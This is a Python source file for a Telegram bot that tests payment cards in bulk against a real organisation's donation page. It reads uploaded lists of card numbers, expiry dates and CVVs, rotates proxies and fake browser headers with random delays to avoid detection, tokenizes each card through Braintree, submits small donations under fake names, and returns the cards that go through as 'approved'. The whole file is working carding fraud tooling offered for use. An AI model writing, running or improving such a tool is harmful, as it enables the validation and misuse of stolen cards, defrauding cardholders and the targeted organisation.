#!/usr/bin/env python3
"""
DSA USA Card Checker - Telegram Bot (Production Ready)
Features: 10 combo files + Multi-proxy rotation + Advanced threading
"""

import os
import json
import time
import random
import asyncio
import threading
import logging
from datetime import datetime
from queue import Queue
from typing import Dict, List, Optional
import requests
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (
    Application,
    CommandHandler,
    MessageHandler,
    CallbackQueryHandler,
    ContextTypes,
    filters,
)

# Setup logging
logging.basicConfig(
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    level=logging.INFO
)
logger = logging.getLogger(__name__)

# ============================================================================
# CONFIGURATION
# ============================================================================

# Bot token from environment or default
BOT_TOKEN = os.getenv('BOT_TOKEN', 'YOUR_BOT_TOKEN_HERE')

# Admin user IDs from environment or default
try:
    ADMIN_IDS = json.loads(os.getenv('ADMIN_IDS', '[123456789]'))
except:
    ADMIN_IDS = [123456789]

# Global settings
DEFAULT_SETTINGS = {
    'threads': 4,
    'min_delay': 5,
    'max_delay': 10,
    'batch_size': 50,
    'batch_break': 30,
}

# User sessions storage
user_sessions: Dict[int, dict] = {}
session_locks: Dict[int, threading.Lock] = {}

# ============================================================================
# CARD CHECKER ENGINE
# ============================================================================

USER_AGENTS = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Safari/605.1.15',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Safari/537.36',
    'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:120.0) Gecko/20100101 Firefox/120.0',
]

ACCEPT_LANGUAGES = [
    'en-US,en;q=0.9',
    'en-GB,en;q=0.9',
    'en-US,en;q=0.9,es;q=0.8',
    'en-CA,en;q=0.9',
    'en-US,en;q=0.9,fr;q=0.8',
]

class ProxyManager:
    """Manage multiple proxies with health checking and rotation"""
    
    def __init__(self, proxy_list: List[str]):
        self.proxies = []
        self.proxy_stats = {}
        self.current_index = 0
        self.lock = threading.Lock()
        
        for proxy in proxy_list:
            parsed = self.parse_proxy(proxy)
            if parsed:
                self.proxies.append(parsed)
                self.proxy_stats[parsed['http']] = {
                    'success': 0,
                    'failed': 0,
                    'avg_time': 0,
                    'active': True
                }
        
        logger.info(f"ProxyManager initialized with {len(self.proxies)} proxies")
    
    def parse_proxy(self, proxy_str: str) -> Optional[dict]:
        """Parse proxy string to dict"""
        try:
            proxy_str = proxy_str.strip()
            
            # Format: host:port:user:pass
            if proxy_str.count(':') == 3:
                host, port, user, password = proxy_str.split(':')
                proxy_url = f"http://{user}:{password}@{host}:{port}"
            # Format: user:pass@host:port
            elif '@' in proxy_str:
                proxy_url = f"http://{proxy_str}"
            # Format: http://user:pass@host:port
            elif proxy_str.startswith('http'):
                proxy_url = proxy_str
            else:
                return None
            
            return {'http': proxy_url, 'https': proxy_url}
        except Exception as e:
            logger.error(f"Failed to parse proxy: {proxy_str} - {e}")
            return None
    
    def get_next_proxy(self) -> Optional[dict]:
        """Get next active proxy with round-robin"""
        with self.lock:
            if not self.proxies:
                return None
            
            # Try to find active proxy
            attempts = 0
            while attempts < len(self.proxies):
                proxy = self.proxies[self.current_index]
                self.current_index = (self.current_index + 1) % len(self.proxies)
                
                if self.proxy_stats[proxy['http']]['active']:
                    return proxy
                
                attempts += 1
            
            return None
    
    def report_success(self, proxy: dict, response_time: float):
        """Report successful request"""
        with self.lock:
            key = proxy['http']
            if key in self.proxy_stats:
                stats = self.proxy_stats[key]
                stats['success'] += 1
                total = stats['success'] + stats['failed']
                stats['avg_time'] = ((stats['avg_time'] * (total - 1)) + response_time) / total
    
    def report_failure(self, proxy: dict):
        """Report failed request"""
        with self.lock:
            key = proxy['http']
            if key in self.proxy_stats:
                stats = self.proxy_stats[key]
                stats['failed'] += 1
                
                # Disable if too many failures
                if stats['failed'] > 10 and stats['failed'] / (stats['success'] + stats['failed']) > 0.8:
                    stats['active'] = False
                    logger.warning(f"Proxy disabled due to high failure rate: {key}")
    
    def get_stats(self) -> str:
        """Get proxy statistics"""
        lines = ["📊 Proxy Statistics:\n"]
        for proxy_url, stats in self.proxy_stats.items():
            status = "✅" if stats['active'] else "❌"
            host = proxy_url.split('@')[-1].split(':')[0] if '@' in proxy_url else proxy_url.split('//')[1].split(':')[0]
            lines.append(
                f"{status} {host}: {stats['success']} ✅ / {stats['failed']} ❌ "
                f"({stats['avg_time']:.2f}s avg)"
            )
        return '\n'.join(lines)

class CardCheckerSession:
    """Session for checking cards"""
    
    def __init__(self, thread_id: int, proxy_manager: Optional[ProxyManager] = None):
        self.thread_id = thread_id
        self.proxy_manager = proxy_manager
        self.session = requests.Session()
        self.client_token = None
        self.auth_fingerprint = None
        self.cards_processed = 0
        
    def get_headers(self):
        return {
            'Accept': 'application/json, text/plain, */*',
            'Accept-Language': random.choice(ACCEPT_LANGUAGES),
            'User-Agent': random.choice(USER_AGENTS),
            'Referer': 'https://act.dsausa.org/donate/donation/',
            'Origin': 'https://act.dsausa.org'
        }
    
    def get_proxy(self):
        if self.proxy_manager:
            return self.proxy_manager.get_next_proxy()
        return None
    
    def get_client_token(self, retry=0):
        """Get Braintree client token"""
        if self.client_token and self.cards_processed < 5:
            return {'success': True, 'client_token': self.client_token, 'auth_fingerprint': self.auth_fingerprint}
        
        url = "https://act.dsausa.org/context/donation?callback=actionkit.forms.onContextLoaded&form_name=act&required=email&required=country&required=first_name&required=last_name&required=state&required=zip&required=card_num&required=exp_date_month&required=exp_date_year&required=card_code&format=json"
        
        proxy = self.get_proxy()
        start_time = time.time()
        
        try:
            response = self.session.get(url, headers=self.get_headers(), proxies=proxy, timeout=30)
            
            if response.status_code == 200:
                try:
                    data = response.json()
                    if 'client_token' in data:
                        import base64
                        decoded = base64.b64decode(data['client_token'])
                        token_data = json.loads(decoded)
                        
                        self.client_token = data['client_token']
                        self.auth_fingerprint = token_data.get('authorizationFingerprint')
                        self.cards_processed = 0
                        
                        if proxy and self.proxy_manager:
                            self.proxy_manager.report_success(proxy, time.time() - start_time)
                        
                        return {'success': True, 'client_token': self.client_token, 'auth_fingerprint': self.auth_fingerprint}
                except Exception as e:
                    logger.error(f"Token parsing error: {e}")
            
            if proxy and self.proxy_manager:
                self.proxy_manager.report_failure(proxy)
            
            if retry < 3:
                time.sleep(2 ** retry)
                return self.get_client_token(retry + 1)
            
            return {'success': False, 'error': f"HTTP {response.status_code}"}
        except Exception as e:
            logger.error(f"Token request error: {e}")
            if proxy and self.proxy_manager:
                self.proxy_manager.report_failure(proxy)
            
            if retry < 3:
                time.sleep(2)
                return self.get_client_token(retry + 1)
            return {'success': False, 'error': str(e)[:50]}
    
    def tokenize_card(self, card_number, exp_month, exp_year, cvv, auth_fingerprint, retry=0):
        """Tokenize card"""
        url = "https://payments.braintree-api.com/graphql"
        
        headers = self.get_headers()
        headers.update({
            'Authorization': f'Bearer {auth_fingerprint}',
            'Braintree-Version': '2018-05-10',
            'Content-Type': 'application/json',
        })
        
        payload = {
            "clientSdkMetadata": {"source": "client", "integration": "custom"},
            "query": "mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) { tokenizeCreditCard(input: $input) { token } }",
            "variables": {
                "input": {
                    "creditCard": {
                        "number": card_number.replace(' ', ''),
                        "expirationMonth": f"{exp_month:02d}",
                        "expirationYear": str(exp_year),
                        "cvv": str(cvv)
                    }
                }
            }
        }
        
        proxy = self.get_proxy()
        
        try:
            response = self.session.post(url, headers=headers, json=payload, proxies=proxy, timeout=30)
            
            if response.status_code == 200:
                data = response.json()
                if 'data' in data and 'tokenizeCreditCard' in data['data']:
                    return {'success': True, 'payment_nonce': data['data']['tokenizeCreditCard']['token']}
            
            if retry < 3:
                time.sleep(2 ** retry)
                return self.tokenize_card(card_number, exp_month, exp_year, cvv, auth_fingerprint, retry + 1)
            
            return {'success': False, 'error': 'Tokenization failed'}
        except Exception as e:
            logger.error(f"Tokenization error: {e}")
            if retry < 3:
                return self.tokenize_card(card_number, exp_month, exp_year, cvv, auth_fingerprint, retry + 1)
            return {'success': False, 'error': str(e)[:50]}
    
    def submit_donation(self, payment_nonce, card_number, retry=0):
        """Submit donation"""
        url = "https://act.dsausa.org/act/"
        
        headers = self.get_headers()
        headers['Content-Type'] = 'application/x-www-form-urlencoded'
        
        data = {
            'page': 'donation',
            'payment_method_nonce': payment_nonce,
            'card_prefix': card_number[:6],
            'amount': '2.00',
            'email': f'test{random.randint(1000,9999)}@example.com',
            'first_name': 'Test',
            'last_name': 'User',
            'city': 'Boston',
            'state': 'MA',
            'zip': '02101',
            'country': 'United States'
        }
        
        proxy = self.get_proxy()
        
        try:
            response = self.session.post(url, headers=headers, data=data, proxies=proxy, timeout=30, allow_redirects=False)
            
            if response.status_code == 202:
                if retry < 2:
                    time.sleep(10 * (retry + 1))
                    return self.submit_donation(payment_nonce, card_number, retry + 1)
                return {'success': False, 'error': 'HTTP 202'}
            
            if response.status_code in [200, 302]:
                if response.status_code == 302 and 'thanks' in response.headers.get('Location', '').lower():
                    return {'success': True}
                
                text = response.text.lower()
                if 'thank' in text or 'success' in text:
                    return {'success': True}
                elif 'declined' in text:
                    return {'success': False, 'error': 'Declined'}
            
            if retry < 3:
                time.sleep(2 ** retry)
                return self.submit_donation(payment_nonce, card_number, retry + 1)
            
            return {'success': False, 'error': f"HTTP {response.status_code}"}
        except Exception as e:
            logger.error(f"Donation error: {e}")
            if retry < 3:
                return self.submit_donation(payment_nonce, card_number, retry + 1)
            return {'success': False, 'error': str(e)[:50]}
    
    def check_card(self, card_number, exp_month, exp_year, cvv):
        """Check single card"""
        token_result = self.get_client_token()
        if not token_result['success']:
            return {'card': f"{card_number}|{exp_month:02d}|{exp_year}|{cvv}", 'status': 'ERROR', 'reason': token_result['error']}
        
        tokenize_result = self.tokenize_card(card_number, exp_month, exp_year, cvv, token_result['auth_fingerprint'])
        if not tokenize_result['success']:
            return {'card': f"{card_number}|{exp_month:02d}|{exp_year}|{cvv}", 'status': 'DECLINED', 'reason': tokenize_result['error']}
        
        donation_result = self.submit_donation(tokenize_result['payment_nonce'], card_number)
        self.cards_processed += 1
        
        if donation_result['success']:
            return {'card': f"{card_number}|{exp_month:02d}|{exp_year}|{cvv}", 'status': 'APPROVED', 'reason': 'Approved'}
        else:
            return {'card': f"{card_number}|{exp_month:02d}|{exp_year}|{cvv}", 'status': 'DECLINED', 'reason': donation_result.get('error', 'Unknown')}

def parse_card_line(line: str):
    """Parse card from line"""
    line = line.strip()
    if not line or line.startswith('#'):
        return None
    
    for sep in ['|', '/', ':', ';', ',']:
        if sep in line:
            parts = [p.strip() for p in line.split(sep)]
            if len(parts) >= 4:
                try:
                    card_number = parts[0].replace(' ', '')
                    exp_month = int(parts[1])
                    exp_year = int(parts[2])
                    if exp_year < 100:
                        exp_year += 2000
                    cvv = parts[3]
                    return (card_number, exp_month, exp_year, cvv)
                except:
                    continue
    return None

def worker_thread(thread_id, cards_queue, results_queue, proxy_manager, settings, stop_flag):
    """Worker thread for checking cards"""
    logger.info(f"Thread {thread_id} started")
    checker = CardCheckerSession(thread_id, proxy_manager)
    
    while not stop_flag.is_set():
        try:
            card = cards_queue.get(timeout=1)
            if card is None:
                break
            
            card_number, exp_month, exp_year, cvv = card
            
            # Random delay
            delay = random.uniform(settings['min_delay'], settings['max_delay'])
            time.sleep(delay)
            
            # Check card
            result = checker.check_card(card_number, exp_month, exp_year, cvv)
            results_queue.put(result)
            
            cards_queue.task_done()
        except Exception as e:
            logger.error(f"Thread {thread_id} error: {e}")
            continue
    
    logger.info(f"Thread {thread_id} stopped")

# ============================================================================
# TELEGRAM BOT HANDLERS
# ============================================================================

def get_session_lock(user_id: int) -> threading.Lock:
    """Get or create lock for user session"""
    if user_id not in session_locks:
        session_locks[user_id] = threading.Lock()
    return session_locks[user_id]

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Start command"""
    user_id = update.effective_user.id
    
    # Initialize user session
    if user_id not in user_sessions:
        user_sessions[user_id] = {
            'settings': DEFAULT_SETTINGS.copy(),
            'combo_files': [],
            'proxy_list': [],
            'checking': False,
            'stop_requested': False,
            'results': {'approved': [], 'declined': [], 'errors': []},
        }
    
    keyboard = [
        [InlineKeyboardButton("📁 Upload Combo Files", callback_data='upload_combos')],
        [InlineKeyboardButton("🌐 Upload Proxies", callback_data='upload_proxies')],
        [InlineKeyboardButton("⚙️ Settings", callback_data='settings')],
        [InlineKeyboardButton("🚀 Start Checking", callback_data='start_check')],
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    await update.message.reply_text(
        "🎯 *DSA USA Card Checker Bot*\n\n"
        "Features:\n"
        "✅ Up to 10 combo files\n"
        "✅ Multi-proxy rotation\n"
        "✅ 1-20 threads\n"
        "✅ Real-time progress\n\n"
        "Choose an option:",
        parse_mode='Markdown',
        reply_markup=reply_markup
    )

async def button_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle button callbacks"""
    query = update.callback_query
    await query.answer()
    
    user_id = query.from_user.id
    data = query.data
    
    if data == 'upload_combos':
        await query.edit_message_text(
            "📁 *Upload Combo Files*\n\n"
            "Send me up to 10 combo files (.txt)\n"
            "Format: `card|month|year|cvv`\n\n"
            "When done, use /done",
            parse_mode='Markdown'
        )
    
    elif data == 'upload_proxies':
        await query.edit_message_text(
            "🌐 *Upload Proxy List*\n\n"
            "Send me a proxy list file (.txt)\n"
            "Formats supported:\n"
            "• `host:port:user:pass`\n"
            "• `user:pass@host:port`\n"
            "• `http://user:pass@host:port`\n\n"
            "When done, use /done",
            parse_mode='Markdown'
        )
    
    elif data == 'settings':
        session = user_sessions[user_id]
        settings = session['settings']
        
        keyboard = [
            [InlineKeyboardButton(f"🧵 Threads: {settings['threads']}", callback_data='info_threads')],
            [InlineKeyboardButton(f"⏱ Delay: {settings['min_delay']}-{settings['max_delay']}s", callback_data='info_delay')],
            [InlineKeyboardButton(f"📦 Batch: {settings['batch_size']} cards", callback_data='info_batch')],
            [InlineKeyboardButton("🔙 Back", callback_data='back_main')],
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        await query.edit_message_text(
            "⚙️ *Settings*\n\n"
            "Current configuration:\n"
            f"• Threads: {settings['threads']}\n"
            f"• Delay: {settings['min_delay']}-{settings['max_delay']}s\n"
            f"• Batch size: {settings['batch_size']}\n"
            f"• Batch break: {settings['batch_break']}s",
            parse_mode='Markdown',
            reply_markup=reply_markup
        )
    
    elif data == 'start_check':
        session = user_sessions[user_id]
        
        if not session['combo_files']:
            await query.edit_message_text("❌ No combo files uploaded!\n\nUse /start to upload files.")
            return
        
        if session['checking']:
            await query.edit_message_text("⚠️ Already checking! Use /status to see progress.")
            return
        
        # Start checking in background
        asyncio.create_task(start_checking(user_id, context))
        
        await query.edit_message_text(
            "🚀 *Checking Started!*\n\n"
            "Use /status to see progress\n"
            "Use /stop to stop checking",
            parse_mode='Markdown'
        )
    
    elif data == 'back_main':
        keyboard = [
            [InlineKeyboardButton("📁 Upload Combo Files", callback_data='upload_combos')],
            [InlineKeyboardButton("🌐 Upload Proxies", callback_data='upload_proxies')],
            [InlineKeyboardButton("⚙️ Settings", callback_data='settings')],
            [InlineKeyboardButton("🚀 Start Checking", callback_data='start_check')],
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        await query.edit_message_text(
            "🎯 *DSA USA Card Checker Bot*\n\n"
            "Choose an option:",
            parse_mode='Markdown',
            reply_markup=reply_markup
        )

async def handle_document(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle uploaded files"""
    user_id = update.effective_user.id
    
    if user_id not in user_sessions:
        await update.message.reply_text("Use /start first!")
        return
    
    session = user_sessions[user_id]
    document = update.message.document
    
    if not document.file_name.endswith('.txt'):
        await update.message.reply_text("❌ Only .txt files allowed!")
        return
    
    # Download file
    file = await context.bot.get_file(document.file_id)
    safe_name = os.path.basename(document.file_name)
    file_path = f"/tmp/{user_id}_{int(time.time())}_{safe_name}"
    await file.download_to_drive(file_path)
    
    # Determine if combo or proxy file
    try:
        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            first_line = f.readline().strip()
    except:
        await update.message.reply_text("❌ Failed to read file!")
        os.remove(file_path)
        return
    
    if '|' in first_line or '/' in first_line:
        # Combo file
        if len(session['combo_files']) >= 10:
            await update.message.reply_text("❌ Maximum 10 combo files!")
            os.remove(file_path)
            return
        
        session['combo_files'].append(file_path)
        await update.message.reply_text(
            f"✅ Combo file added ({len(session['combo_files'])}/10)\n"
            f"📄 {document.file_name}\n\n"
            "Send more files or use /done"
        )
    else:
        # Proxy file
        session['proxy_list'].append(file_path)
        await update.message.reply_text(
            f"✅ Proxy file added\n"
            f"📄 {document.file_name}\n\n"
            "Use /done when ready"
        )

async def done_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Done uploading files"""
    user_id = update.effective_user.id
    
    if user_id not in user_sessions:
        await update.message.reply_text("Use /start first!")
        return
    
    session = user_sessions[user_id]
    
    combo_count = len(session['combo_files'])
    proxy_count = len(session['proxy_list'])
    
    await update.message.reply_text(
        f"✅ *Upload Complete!*\n\n"
        f"📁 Combo files: {combo_count}\n"
        f"🌐 Proxy files: {proxy_count}\n\n"
        "Use /start to begin checking",
        parse_mode='Markdown'
    )

async def status_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Show checking status"""
    user_id = update.effective_user.id
    
    if user_id not in user_sessions:
        await update.message.reply_text("Use /start first!")
        return
    
    session = user_sessions[user_id]
    
    if not session['checking']:
        await update.message.reply_text("❌ Not checking. Use /start to begin.")
        return
    
    results = session['results']
    total = results.get('total_processed', 0)
    approved = len(results['approved'])
    declined = len(results['declined'])
    errors = len(results['errors'])
    
    await update.message.reply_text(
        f"📊 *Checking Status*\n\n"
        f"Total: {total}\n"
        f"✅ Approved: {approved}\n"
        f"❌ Declined: {declined}\n"
        f"⚠️ Errors: {errors}\n",
        parse_mode='Markdown'
    )

async def stop_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Stop checking"""
    user_id = update.effective_user.id
    
    if user_id not in user_sessions:
        await update.message.reply_text("Use /start first!")
        return
    
    session = user_sessions[user_id]
    
    if not session['checking']:
        await update.message.reply_text("❌ Not checking.")
        return
    
    session['stop_requested'] = True
    await update.message.reply_text("⏹ Stopping... Please wait.")

async def start_checking(user_id: int, context: ContextTypes.DEFAULT_TYPE):
    """Start checking cards (background task)"""
    session = user_sessions[user_id]
    lock = get_session_lock(user_id)
    
    with lock:
        session['checking'] = True
        session['stop_requested'] = False
        session['results'] = {'approved': [], 'declined': [], 'errors': [], 'total_processed': 0}
    
    logger.info(f"Starting check for user {user_id}")
    
    # Load all cards
    all_cards = []
    for file_path in session['combo_files']:
        try:
            with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
                for line in f:
                    parsed = parse_card_line(line)
                    if parsed:
                        all_cards.append(parsed)
        except Exception as e:
            logger.error(f"Failed to load combo file: {e}")
    
    total_cards = len(all_cards)
    logger.info(f"Loaded {total_cards} cards for user {user_id}")
    
    if total_cards == 0:
        await context.bot.send_message(user_id, "❌ No valid cards found!")
        with lock:
            session['checking'] = False
        return
    
    # Load proxies
    proxy_manager = None
    if session['proxy_list']:
        proxies = []
        for file_path in session['proxy_list']:
            try:
                with open(file_path, 'r') as f:
                    proxies.extend([line.strip() for line in f if line.strip()])
            except Exception as e:
                logger.error(f"Failed to load proxy file: {e}")
        
        if proxies:
            proxy_manager = ProxyManager(proxies)
            await context.bot.send_message(user_id, f"✅ Loaded {len(proxies)} proxies")
    
    # Setup queues
    cards_queue = Queue()
    results_queue = Queue()
    stop_flag = threading.Event()
    
    # Add cards to queue
    for card in all_cards:
        cards_queue.put(card)
    
    # Start worker threads
    settings = session['settings']
    num_threads = settings['threads']
    threads = []
    
    for i in range(num_threads):
        t = threading.Thread(
            target=worker_thread,
            args=(i+1, cards_queue, results_queue, proxy_manager, settings, stop_flag)
        )
        t.start()
        threads.append(t)
    
    logger.info(f"Started {num_threads} worker threads for user {user_id}")
    await context.bot.send_message(user_id, f"🚀 Started {num_threads} threads!")
    
    # Monitor progress
    last_update = time.time()
    update_interval = 30  # Send update every 30 seconds
    
    while True:
        # Check if stop requested
        if session['stop_requested']:
            stop_flag.set()
            break
        
        # Collect results
        while not results_queue.empty():
            result = results_queue.get()
            session['results']['total_processed'] += 1
            
            if result['status'] == 'APPROVED':
                session['results']['approved'].append(result)
            elif result['status'] == 'DECLINED':
                session['results']['declined'].append(result)
            else:
                session['results']['errors'].append(result)
        
        # Send progress update
        if time.time() - last_update > update_interval:
            total = session['results']['total_processed']
            approved = len(session['results']['approved'])
            declined = len(session['results']['declined'])
            errors = len(session['results']['errors'])
            
            progress = (total / total_cards) * 100 if total_cards > 0 else 0
            
            await context.bot.send_message(
                user_id,
                f"📊 Progress: {progress:.1f}%\n"
                f"Total: {total}/{total_cards}\n"
                f"✅ Approved: {approved}\n"
                f"❌ Declined: {declined}\n"
                f"⚠️ Errors: {errors}"
            )
            
            last_update = time.time()
        
        # Check if done
        if cards_queue.empty() and results_queue.empty():
            break
        
        await asyncio.sleep(1)
    
    # Stop threads
    stop_flag.set()
    for _ in range(num_threads):
        cards_queue.put(None)
    
    for t in threads:
        t.join(timeout=10)
    
    logger.info(f"Checking complete for user {user_id}")
    
    # Collect remaining results
    while not results_queue.empty():
        result = results_queue.get()
        session['results']['total_processed'] += 1
        
        if result['status'] == 'APPROVED':
            session['results']['approved'].append(result)
        elif result['status'] == 'DECLINED':
            session['results']['declined'].append(result)
        else:
            session['results']['errors'].append(result)
    
    # Save results
    approved_file = f"/tmp/approved_{user_id}_{int(time.time())}.txt"
    try:
        with open(approved_file, 'w') as f:
            for result in session['results']['approved']:
                f.write(result['card'] + '\n')
    except Exception as e:
        logger.error(f"Failed to save results: {e}")
    
    # Send results
    total = session['results']['total_processed']
    approved = len(session['results']['approved'])
    declined = len(session['results']['declined'])
    errors = len(session['results']['errors'])
    
    await context.bot.send_message(
        user_id,
        f"✅ *Checking Complete!*\n\n"
        f"Total: {total}\n"
        f"✅ Approved: {approved}\n"
        f"❌ Declined: {declined}\n"
        f"⚠️ Errors: {errors}",
        parse_mode='Markdown'
    )
    
    if os.path.exists(approved_file) and approved > 0:
        try:
            await context.bot.send_document(
                chat_id=user_id,
                document=open(approved_file, 'rb'),
                caption=f"✅ Approved cards: {approved}"
            )
        except Exception as e:
            logger.error(f"Failed to send results file: {e}")
        finally:
            try:
                os.remove(approved_file)
            except:
                pass
    
    # Cleanup files
    for file_path in session['combo_files'] + session['proxy_list']:
        try:
            os.remove(file_path)
        except:
            pass
    
    with lock:
        session['checking'] = False
        session['combo_files'] = []
        session['proxy_list'] = []

def main():
    """Start the bot"""
    logger.info("🤖 Starting DSA USA Telegram Bot...")
    
    if BOT_TOKEN == "YOUR_BOT_TOKEN_HERE":
        logger.error("❌ ERROR: BOT_TOKEN not set!")
        logger.error("Set BOT_TOKEN environment variable or edit the code.")
        return
    
    # Create application
    application = Application.builder().token(BOT_TOKEN).build()
    
    # Add handlers
    application.add_handler(CommandHandler("start", start))
    application.add_handler(CommandHandler("done", done_command))
    application.add_handler(CommandHandler("status", status_command))
    application.add_handler(CommandHandler("stop", stop_command))
    application.add_handler(CallbackQueryHandler(button_callback))
    application.add_handler(MessageHandler(filters.Document.ALL, handle_document))
    
    # Start bot
    logger.info("✅ Bot started! Press Ctrl+C to stop.")
    application.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__ == "__main__":
    main()
